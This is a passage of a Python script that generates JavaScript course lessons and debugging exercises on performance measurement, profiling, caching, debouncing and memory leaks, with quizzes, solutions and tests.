    //   wrapper.stats() returns { name, calls, median, max } of recorded durations (median: nearest-rank p50)
    // The clock is injected so tests are deterministic.
    let now = 0;
    const clock = () => now;
    const slowAdd = timed("add", (a, b) => { now += a; return a + b; }, clock);
    console.log(slowAdd(5, 1), slowAdd(2, 2), slowAdd(9, 0));
    console.log(JSON.stringify(slowAdd.stats()));
    const fetchUser = timed("fetchUser", async (id) => { now += 40; return { id }; }, clock);
    fetchUser(7).then((u) => console.log(u.id, JSON.stringify(fetchUser.stats())));
   """,
   "instructions": ["Write `timed(name, fn, clock)`.", "If fn returns a promise, record the time when it settles.", "Press **Run Tests**."],
   "sampleInput": "three sync calls and one async call", "expectedOutput": "6 4 9\n{\"name\":\"add\",\"calls\":3,\"median\":5,\"max\":9}\n7 {\"name\":\"fetchUser\",\"calls\":1,\"median\":40,\"max\":40}",
   "hints": ["const start = clock(); const result = fn(...args);", "if (result && typeof result.then === \"function\") return result.finally(() => record(clock() - start));", "Attach stats as a property of the wrapper function."],
   "solution": """
    function timed(name, fn, clock = () => performance.now()) {
      const durations = [];
      const record = (d) => durations.push(d);
      function wrapper(...args) {
        const start = clock();
        const result = fn.apply(this, args);
        if (result && typeof result.then === "function") return result.finally(() => record(clock() - start));
        record(clock() - start);
        return result;
      }
      wrapper.stats = () => {
        const sorted = [...durations].sort((a, b) => a - b);
        return { name, calls: sorted.length, median: sorted.length ? sorted[Math.max(1, Math.ceil(sorted.length / 2)) - 1] : null, max: sorted.length ? sorted.at(-1) : null };
      };
      return wrapper;
    }
    let now = 0;
    const clock = () => now;
    const slowAdd = timed("add", (a, b) => { now += a; return a + b; }, clock);
    console.log(slowAdd(5, 1), slowAdd(2, 2), slowAdd(9, 0));
    console.log(JSON.stringify(slowAdd.stats()));
    const fetchUser = timed("fetchUser", async (id) => { now += 40; return { id }; }, clock);
    fetchUser(7).then((u) => console.log(u.id, JSON.stringify(fetchUser.stats())));
   """,
   "tests": [{"name": "Times sync and async calls", "kind": "output", "expect": ["6 4 9", "{\"name\":\"add\",\"calls\":3,\"median\":5,\"max\":9}", "7 {\"name\":\"fetchUser\",\"calls\":1,\"median\":40,\"max\":40}"]},
             {"name": "Errors still recorded", "kind": "value", "expr": "(() => { let t = 0; const f = timed(\"x\", async () => { t += 3; throw new Error(\"no\"); }, () => t); return f().catch(() => f.stats().calls); })()", "expect": 1}]}
 ],
 "prediction": {"code": "const runs = [10, 10, 10, 10, 1000];\nconst mean = runs.reduce((a, b) => a + b) / runs.length;\nconst median = [...runs].sort((a, b) => a - b)[2];\nconsole.log(mean, median);\n", "question": "What is printed?", "options": ["10 10", "208 10", "208 1000", "1000 10"], "answer": 1, "explanation": "One 1,000 ms run lifts the mean to 208 ms; the median stays at the typical 10 ms."},
 "debugging": "debug-124",
 "scenario": {"title": "Proving an optimisation worked", "text": "A team believed their product page was slow because of images. Field data showed LCP p75 of 3.8 s, and a trace showed 1.2 s of JavaScript before the hero image even started loading. Preloading the image and deferring a chat widget brought p75 LCP to 2.1 s, confirmed in RUM a week later.", "code": "const before = 3800, after = 2100;\nconsole.log(\"LCP p75 improved by \" + Math.round((1 - after / before) * 100) + \"%\");\n"},
 "quiz": [
  Q("q-124-1", "Concept", "Why measure before optimising?", ["It is required", "Guesses about bottlenecks are often wrong", "Measuring makes code faster", "To fill reports"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-124-2", "Concept", "Which summary is least affected by a single slow outlier?", ["Mean", "Median", "Max", "Sum"], 1, ["Strongly affected.", "Correct.", "It is the outlier.", "No."]),
  Q("q-124-3", "Concept", "What does INP measure?", ["Load time", "How quickly the page responds to user input", "Layout shifts", "Bundle size"], 1, ["That is LCP.", "Correct.", "That is CLS.", "No."]),
  Q("q-124-4", "Identify the bug", "A benchmark runs each function once and the first one is always slower. Why?", ["The CPU is cold", "No warm-up: the first runs include compilation and optimisation", "Arrays are slower", "performance.now is wrong"], 1, ["Partly, but the main reason is the JIT.", "Correct: warm up and repeat.", "No.", "No."]),
  Q("q-124-5", "Concept", "What is a performance budget?", ["Money for servers", "An agreed limit on a metric that CI can enforce", "A profiler", "A caching rule"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-124-6", "Compare two solutions", "Report API speed as the average or as p95 latency?", ["Average", "p95 (and median)", "Max only", "Min only"], 1, ["Hides slow requests.", "Correct.", "Too noisy.", "Meaningless."])
 ],
 "summary": ["Measure first; optimise what the numbers show.", "Repeat runs and use median and percentiles.", "Know LCP, INP and CLS for web pages.", "Enforce budgets automatically."],
 "relatedProject": "project-49", "next": "lesson-125",
 "prompts": PR("measuring performance", "Explain median, percentiles and Web Vitals using commute times to work as the analogy.", "Give me five sets of timings and ask for the median and p95.", "My optimisation looked faster on my laptop but users see no difference.", "Give me three measurement exercises with fictional timing data.", "Review my benchmark for missing warm-up, single runs and misleading averages.")
}
D124 = {"id": "debug-124", "slug": "timer-outside", "lesson": "lesson-124", "level": 5, "category": "Performance", "title": "The measurement includes the wrong work", "env": "worker",
 "problem": "The report says sorting takes as long as generating the data, because the timer starts before the data is built. Only the sort should be measured.",
 "reproduce": ["Press **Run Code**.", "See which work happens between the two timestamps.", "Move the start of the measurement."],
 "expected": "sorted 20000 items\nmeasured only the sort: true", "actual": "measured only the sort: false",
 "broken": """
  let marks = [];
  const mark = (label) => marks.push(label);
  mark("start");
  const data = Array.from({ length: 20000 }, (_, i) => (i * 7919) % 20000);
  mark("data ready");
  data.sort((a, b) => a - b);
  mark("end");
  console.log("sorted " + data.length + " items");
  console.log("measured only the sort: " + (marks.indexOf("start") > marks.indexOf("data ready") - 1 && marks[0] !== "start"));
 """,
 "fixed": """
  let marks = [];
  const mark = (label) => marks.push(label);
  const data = Array.from({ length: 20000 }, (_, i) => (i * 7919) % 20000);
  mark("data ready");
  mark("start");
  data.sort((a, b) => a - b);
  mark("end");
  console.log("sorted " + data.length + " items");
  console.log("measured only the sort: " + (marks.indexOf("start") > marks.indexOf("data ready") - 1 && marks[0] !== "start"));
 """,
 "hints": ["What runs between start and end?", "Generating the data is not part of sorting.", "Start the measurement after the data is ready."],
 "tests": [{"name": "Measures only the sort", "kind": "output", "expect": ["sorted 20000 items", "measured only the sort: true"]}],
 "rootCause": "The start mark was placed before the data was generated, so the measurement mixed setup work with the work being measured.",
 "prevention": ["Put marks tightly around the code under test.", "Name marks after the phase they measure.", "Measure setup separately if it matters."]}

# ------------------------------------------------------------------ Lesson 125
L125 = {
 "number": 125,
 "openingQuestion": "You have found the slow part. What do you change: the algorithm, the data structure, how often it runs, or how much memory it keeps?",
 "objective": "Profile and optimise: choose better algorithms and data structures, cache and memoise wisely, debounce and batch work, avoid layout thrashing, and find and fix memory leaks.",
 "prerequisites": ["lesson-124"], "estimatedMinutes": 55, "skills": ["performance", "memory"],
 "starter": {"code": "let steps = 0;\nfunction fib(n) { steps++; return n < 2 ? n : fib(n - 1) + fib(n - 2); }\nconsole.log(fib(20), \"in\", steps, \"calls\");\nconst memo = new Map();\nlet memoSteps = 0;\nfunction fastFib(n) { memoSteps++; if (n < 2) return n; if (!memo.has(n)) memo.set(n, fastFib(n - 1) + fastFib(n - 2)); return memo.get(n); }\nconsole.log(fastFib(20), \"in\", memoSteps, \"calls\");\n",
  "note": "Exact times vary by device, so examples count operations, which show the improvement the same way everywhere."},
 "beginner": [
  "A **profiler** (the DevTools Performance panel, or `node --cpu-prof`) records where time is spent, function by function. Optimise the hottest function first.",
  "The biggest wins usually come from doing less work: a better **algorithm** (from O(n²) to O(n)), the right **data structure** (a Set or Map for lookups), or not repeating work (**caching**).",
  "In the browser, events such as scrolling and typing can fire dozens of times per second. **Debounce** or **throttle** expensive handlers so they run less often.",
  "**Memory leaks** happen when objects stay reachable after they are no longer needed: growing caches, forgotten event listeners, timers that never stop."
 ],
 "professional": [
  "Big-O tells you how work grows. Counting operations on realistic sizes, then confirming with the profiler, beats micro-optimising lines that barely run.",
  "Avoid **layout thrashing**: reading layout (offsetHeight, getBoundingClientRect) after writing styles forces the browser to recalculate layout every time. Read all, then write all, or use requestAnimationFrame.",
  "Caches need limits and invalidation: use an LRU (least recently used) policy, a time-to-live, or WeakMap when the cache key is an object whose lifetime should decide the entry's.",
  "Find leaks with heap snapshots: take one, repeat the action, take another and compare which object counts keep growing. Detached DOM nodes and closures holding large data are common culprits."
 ],
 "definitions": [
  {"term": "Profiler", "definition": "A tool that records where a program spends time or memory."},
  {"term": "Big-O notation", "definition": "A description of how work grows with input size, such as O(n) or O(n²)."},
  {"term": "Memoisation", "definition": "Caching a function's results by its arguments so repeated calls are fast."},
  {"term": "Debounce", "definition": "Delaying a function until calls have stopped for a set time."},
  {"term": "Memory leak", "definition": "Memory that stays in use because objects remain reachable after they are no longer needed."}
 ],
 "visual": {"object": "object-097", "title": "Memory and reference explorer", "caption": "See which references keep objects alive, how a leak grows, and how removing a listener or using a WeakMap releases memory."},
 "examples": [
  EX("big-o", "From O(n²) to O(n)", "Finding duplicates with nested loops versus a Set: count the comparisons.", """
    function dupesNested(items) {
      let ops = 0; const found = new Set();
      for (let i = 0; i < items.length; i++) for (let j = i + 1; j < items.length; j++) { ops++; if (items[i] === items[j]) found.add(items[i]); }
      return { found: found.size, ops };
    }
    function dupesSet(items) {
      let ops = 0; const seen = new Set(), found = new Set();
      for (const x of items) { ops++; if (seen.has(x)) found.add(x); else seen.add(x); }
      return { found: found.size, ops };
    }
    for (const n of [100, 1000, 1400]) {
      const items = Array.from({ length: n }, (_, i) => i % (n / 2));
      const a = dupesNested(items), b = dupesSet(items);
      console.log(String(n).padStart(4), "items: nested", String(a.ops).padStart(7), "ops | Set", String(b.ops).padStart(4), "ops | same result:", a.found === b.found);
    }
   """, [" 100 items: nested    4950 ops | Set  100 ops | same result: true", "1000 items: nested  499500 ops | Set 1000 ops | same result: true", "1400 items: nested  979300 ops | Set 1400 ops | same result: true"], ["Optimising a loop body by a few percent while the algorithm is quadratic."], "Count operations for 2,000 items and predict them first.", ["Big-O", "Set"], "performance", "data cleaning"),
  EX("lru-cache", "A bounded LRU cache", "Memoisation with a size limit: the least recently used entry is evicted.", """
    function createLru(limit) {
      const map = new Map();
      return {
        get(key) { if (!map.has(key)) return undefined; const v = map.get(key); map.delete(key); map.set(key, v); return v; },
        set(key, value) { map.delete(key); map.set(key, value); if (map.size > limit) map.delete(map.keys().next().value); },
        keys: () => [...map.keys()]
      };
    }
    let computed = 0;
    const cache = createLru(3);
    function price(sku) { const hit = cache.get(sku); if (hit !== undefined) return hit; computed++; const v = sku.length * 10; cache.set(sku, v); return v; }
    for (const sku of ["pen", "ink", "pad", "pen", "lamp", "ink", "pen"]) price(sku);
    console.log("computed", computed, "of 7 lookups; cache now", cache.keys());
   """, ["computed 5 of 7 lookups; cache now [\"lamp\", \"ink\", \"pen\"]"], ["Memoising into a plain object that grows forever."], "Add a hit-rate counter.", ["memoisation", "LRU", "Map order"], "performance", "pricing", difficulty="intermediate"),
  EX("debounce", "Debouncing a search box", "Only the last keystroke in a burst triggers a search.", """
    function debounce(fn, ms) {
      let id;
      return (...args) => { clearTimeout(id); id = setTimeout(() => fn(...args), ms); };
    }
    let searches = 0;
    const search = debounce((q) => { searches++; console.log("search for", JSON.stringify(q)); }, 50);
    const typed = ["l", "la", "lam", "lamp"];
    typed.forEach((q, i) => setTimeout(() => search(q), i * 10));
    setTimeout(() => search("lamps"), 100);
    setTimeout(() => console.log("keystrokes:", typed.length + 1, "| searches:", searches), 200);
   """, ["search for \"lamp\"", "search for \"lamps\"", "keystrokes: 5 | searches: 2"], ["Calling the API on every keystroke, flooding the server and showing out-of-order results."], "Write throttle(fn, ms), which runs at most once per interval.", ["debounce", "timers"], "performance", "search", difficulty="intermediate"),
  EX("leak", "A leak and its fix", "A listener registry keeps every closed widget alive; WeakRef-free fix: unsubscribe on close.", """
    const listeners = new Set();
    const bus = { on: (fn) => { listeners.add(fn); return () => listeners.delete(fn); }, emit: (x) => listeners.forEach((fn) => fn(x)) };
    function openWidget(leaky) {
      const bigData = new Array(10000).fill("row");          // kept alive by the listener closure
      const off = bus.on(() => bigData.length);
      return { close: () => { if (!leaky) off(); } };
    }
    for (let i = 0; i < 50; i++) openWidget(true).close();
    console.log("leaky: listeners still registered:", listeners.size);
    listeners.clear();
    for (let i = 0; i < 50; i++) openWidget(false).close();
    console.log("fixed: listeners still registered:", listeners.size);
   """, ["leaky: listeners still registered: 50", "fixed: listeners still registered: 0"], ["Adding listeners when a component opens and never removing them when it closes."], "Use an AbortController signal to remove several listeners at once.", ["memory leaks", "closures", "cleanup"], "performance", "dashboard widgets", difficulty="advanced")
 ],
 "exercises": [
  {"type": "A", "slug": "lookup-map", "title": "Look up with a Map", "objective": "Replace a repeated array search with a Map lookup.",
   "starter": """
    const products = Array.from({ length: 2000 }, (_, i) => ({ id: "p" + i, price: i % 50 }));
    const orderIds = Array.from({ length: 2000 }, (_, i) => "p" + ((i * 13) % 2000));
    let comparisons = 0;
    const total = orderIds.reduce((sum, id) => sum + products.find((p) => { comparisons++; return p.id === id; }).price, 0);
    console.log("total:", total);
    console.log("comparisons under 5000:", comparisons < 5000);
   """,
   "prediction": {"question": "Roughly how many comparisons does find make in total?", "options": ["About 2,000", "About 2 million", "About 2,000,000,000", "Exactly 4,000"], "answer": 1, "explanation": "Each of 2,000 lookups scans on average half of 2,000 products: about 2 million comparisons."},
   "instructions": ["Predict, then run.", "Build a Map from id to product once, then look each id up with get (count one comparison per lookup).", "Press **Run Tests**."],
   "sampleInput": "2,000 orders", "expectedOutput": "total: 49000\ncomparisons under 5000: true",
   "hints": ["How many times does find scan the list?", "Build the Map once, before the loop.", "const byId = new Map(products.map((p) => [p.id, p])); ... comparisons++; byId.get(id).price"],
   "solution": """
    const products = Array.from({ length: 2000 }, (_, i) => ({ id: "p" + i, price: i % 50 }));
    const orderIds = Array.from({ length: 2000 }, (_, i) => "p" + ((i * 13) % 2000));
    let comparisons = 0;
    const byId = new Map(products.map((p) => [p.id, p]));
    const total = orderIds.reduce((sum, id) => { comparisons++; return sum + byId.get(id).price; }, 0);
    console.log("total:", total);
    console.log("comparisons under 5000:", comparisons < 5000);
   """,
   "tests": [{"name": "Same total, far fewer comparisons", "kind": "output", "expect": ["total: 49000", "comparisons under 5000: true"]}]},
  {"type": "B", "slug": "memoize", "title": "A memoize helper", "objective": "Write memoize for one-argument functions with an optional size limit.",
   "starter": """
    // memoize(fn, limit = Infinity) returns a function that caches results by its single argument.
    //   - repeated calls with the same argument return the cached result without calling fn
    //   - when the cache would exceed limit entries, remove the OLDEST inserted entry
    //   - memoized.size() returns the number of cached entries
    let calls = 0;
    const square = memoize((n) => { calls++; return n * n; }, 2);
    console.log(square(3), square(3), square(4), square(5), square(3));
    console.log("calls:", calls, "cached:", square.size());
   """,
   "instructions": ["Write `memoize(fn, limit)` using a Map.", "Press **Run Tests**."],
   "sampleInput": "five calls, limit 2", "expectedOutput": "9 9 16 25 9\ncalls: 4 cached: 2",
   "hints": ["if (cache.has(x)) return cache.get(x);", "After set, if (cache.size > limit) delete the first key.", "map.keys().next().value is the oldest key."],
   "solution": """
    function memoize(fn, limit = Infinity) {
      const cache = new Map();
      const memoized = (x) => {
        if (cache.has(x)) return cache.get(x);
        const v = fn(x);
        cache.set(x, v);
        if (cache.size > limit) cache.delete(cache.keys().next().value);
        return v;
      };
      memoized.size = () => cache.size;
      return memoized;
    }
    let calls = 0;
    const square = memoize((n) => { calls++; return n * n; }, 2);
    console.log(square(3), square(3), square(4), square(5), square(3));
    console.log("calls:", calls, "cached:", square.size());
   """,
   "tests": [{"name": "Caches with a limit", "kind": "output", "expect": ["9 9 16 25 9", "calls: 4 cached: 2"]},
             {"name": "Unlimited by default", "kind": "value", "expr": "(() => { const m = memoize((x) => x); for (let i = 0; i < 100; i++) m(i); return m.size(); })()", "expect": 100},
             {"name": "Caches undefined results too", "kind": "value", "expr": "(() => { let n = 0; const m = memoize(() => { n++; return undefined; }); m(1); m(1); return n; })()", "expect": 1}]},
  {"type": "C", "slug": "batch-dom", "title": "Avoid layout thrashing", "objective": "Rewrite a loop that alternates DOM reads and writes so it reads first, then writes.", "env": "dom", "html": '<div id="bars"></div>', "css": "#bars div { height: 10px; background: teal; margin: 2px 0; }",
   "starter": """
    // equalise(container) sets every child's width to the widest child's current width (in px).
    // It must do ALL reads (offsetWidth) before ANY writes (style.width). The counter below records the order of operations.
    const bars = document.querySelector("#bars");
    [40, 120, 80, 60].forEach((w) => { const d = document.createElement("div"); d.style.width = w + "px"; bars.append(d); });
    const log = [];
    const read = (el) => { log.push("R"); return el.offsetWidth; };
    const write = (el, px) => { log.push("W"); el.style.width = px + "px"; };
    function equalise(container) {
      for (const child of container.children) {
        const widest = Math.max(...[...container.children].map(read));
        write(child, widest);
      }
    }
    equalise(bars);
    console.log([...bars.children].map((c) => c.style.width).join(" "));
    console.log("switches between read and write:", log.join("").replace(/(.)\\1+/g, "$1").length - 1);
   """,
   "instructions": ["Rewrite `equalise` so it reads every width once, then writes every width.", "Use the provided read and write helpers.", "Press **Run Tests**."],
   "sampleInput": "four bars", "expectedOutput": "120px 120px 120px 120px\nswitches between read and write: 1",
   "hints": ["Read all widths into an array first.", "Compute the maximum once.", "Then loop again to write."],
   "solution": """
    const bars = document.querySelector("#bars");
    [40, 120, 80, 60].forEach((w) => { const d = document.createElement("div"); d.style.width = w + "px"; bars.append(d); });
    const log = [];
    const read = (el) => { log.push("R"); return el.offsetWidth; };
    const write = (el, px) => { log.push("W"); el.style.width = px + "px"; };
    function equalise(container) {
      const children = [...container.children];
      const widest = Math.max(...children.map(read));
      for (const child of children) write(child, widest);
    }
    equalise(bars);
    console.log([...bars.children].map((c) => c.style.width).join(" "));
    console.log("switches between read and write:", log.join("").replace(/(.)\\1+/g, "$1").length - 1);
   """,
   "tests": [{"name": "Reads then writes", "kind": "output", "expect": ["120px 120px 120px 120px", "switches between read and write: 1"]}]}
 ],
 "prediction": {"code": "const cache = new Map();\nfor (let i = 0; i < 5; i++) cache.set({ id: i }, \"data\");\nconst weak = new WeakMap();\nconsole.log(cache.size, typeof weak.size);\n", "question": "What is printed?", "options": ["5 number", "5 undefined", "0 undefined", "1 number"], "answer": 1, "explanation": "Each {id} is a new object key, so the Map holds 5 entries forever. A WeakMap has no size: its entries disappear when keys are no longer referenced."},
 "debugging": "debug-125",
 "scenario": {"title": "A dashboard that slowed down over the day", "text": "An operations dashboard became sluggish after a few hours. Heap snapshots showed thousands of chart objects still in memory: each refresh created a new chart and subscribed it to live updates without unsubscribing the old one. Cleaning up on refresh kept memory flat all day.", "code": "let subscribed = 0;\nfor (let refresh = 0; refresh < 8; refresh++) subscribed++;\nconsole.log(\"charts still subscribed after 8 refreshes:\", subscribed);\n"},
 "quiz": [
  Q("q-125-1", "Concept", "What should you optimise first?", ["The longest file", "The hottest code the profiler shows", "Every loop", "CSS"], 1, ["No.", "Correct.", "Wasteful.", "Only if measured."]),
  Q("q-125-2", "Concept", "Looking up items by id many times. Which structure fits best?", ["Array with find", "Map", "String", "Nested arrays"], 1, ["O(n) per lookup.", "Correct: O(1) average.", "No.", "No."]),
  Q("q-125-3", "Concept", "What does debouncing do?", ["Runs a function immediately every time", "Waits until calls stop for a while, then runs once", "Runs at most once forever", "Caches results"], 1, ["No.", "Correct.", "No.", "That is memoisation."]),
  Q("q-125-4", "Identify the bug", "Memory grows each time a modal opens and closes. What is a likely cause?", ["CSS animations", "Event listeners added on open are never removed", "Too many functions", "Using const"], 1, ["Unlikely.", "Correct.", "No.", "No."]),
  Q("q-125-5", "Concept", "What causes layout thrashing?", ["Too many CSS files", "Alternating layout reads and style writes in a loop", "Large images", "Using flexbox"], 1, ["No.", "Correct.", "No.", "No."]),
  Q("q-125-6", "Compare two solutions", "Memoise into a plain object forever, or into a bounded LRU cache?", ["Plain object", "Bounded LRU", "Either", "Never cache"], 1, ["Grows without limit.", "Correct.", "No.", "Caching helps when bounded."])
 ],
 "summary": ["Profile, then fix the hottest path.", "Better algorithms and data structures win most.", "Cache with limits; debounce and batch work.", "Clean up listeners and timers to avoid leaks."],
 "relatedProject": "project-49", "next": "lesson-126",
 "prompts": PR("profiling, optimisation and memory", "Explain algorithmic complexity, caching and memory leaks using a library: searching shelves, a front-desk shortlist and books never returned.", "Give me five code snippets and ask for their Big-O and a faster alternative.", "My page gets slower the longer it stays open.", "Give me three optimisation exercises that count operations with fictional data.", "Review my code for O(n²) loops, unbounded caches and listeners that are never removed.")
}
D125 = {"id": "debug-125", "slug": "interval-leak", "lesson": "lesson-125", "level": 5, "category": "Performance", "title": "Closed widgets keep updating", "env": "worker",
 "problem": "Each widget starts a timer when opened. After opening and closing three widgets, all three timers are still running.",
 "reproduce": ["Press **Run Code**.", "Count the active timers after closing.", "Look at what close() does."],
 "expected": "active timers after close: 0", "actual": "active timers after close: 3",
 "broken": """
  const active = new Set();
  function openWidget(name) {
    const id = setInterval(() => {}, 1000);
    active.add(id);
    return { close() { console.log("closed " + name); } };
  }
  for (const n of ["a", "b", "c"]) openWidget(n).close();
  console.log("active timers after close: " + active.size);
  for (const id of active) clearInterval(id);
 """,
 "fixed": """
  const active = new Set();
  function openWidget(name) {
    const id = setInterval(() => {}, 1000);
    active.add(id);
    return { close() { clearInterval(id); active.delete(id); console.log("closed " + name); } };
  }
  for (const n of ["a", "b", "c"]) openWidget(n).close();
  console.log("active timers after close: " + active.size);
  for (const id of active) clearInterval(id);
 """,
 "hints": ["What does close() clean up?", "The interval keeps running and keeps its closure alive.", "Call clearInterval(id) in close and remove it from the set."],
 "tests": [{"name": "Timers stopped", "kind": "output", "expect": ["closed a", "closed b", "closed c", "active timers after close: 0"]}],
 "rootCause": "close() did not clear the interval, so every closed widget's timer kept running and kept its data in memory.",
 "prevention": ["Pair every setInterval and addEventListener with cleanup.", "Return a dispose or close function from anything that starts work.", "Check heap snapshots after repeated open and close."]}

if __name__ == "__main__":
    for L in (L121, L122, L123, L124, L125): write_lesson(L)
    for D in (D121, D122, D123, D124, D125): write_debug(D)
    print("module 25 written")
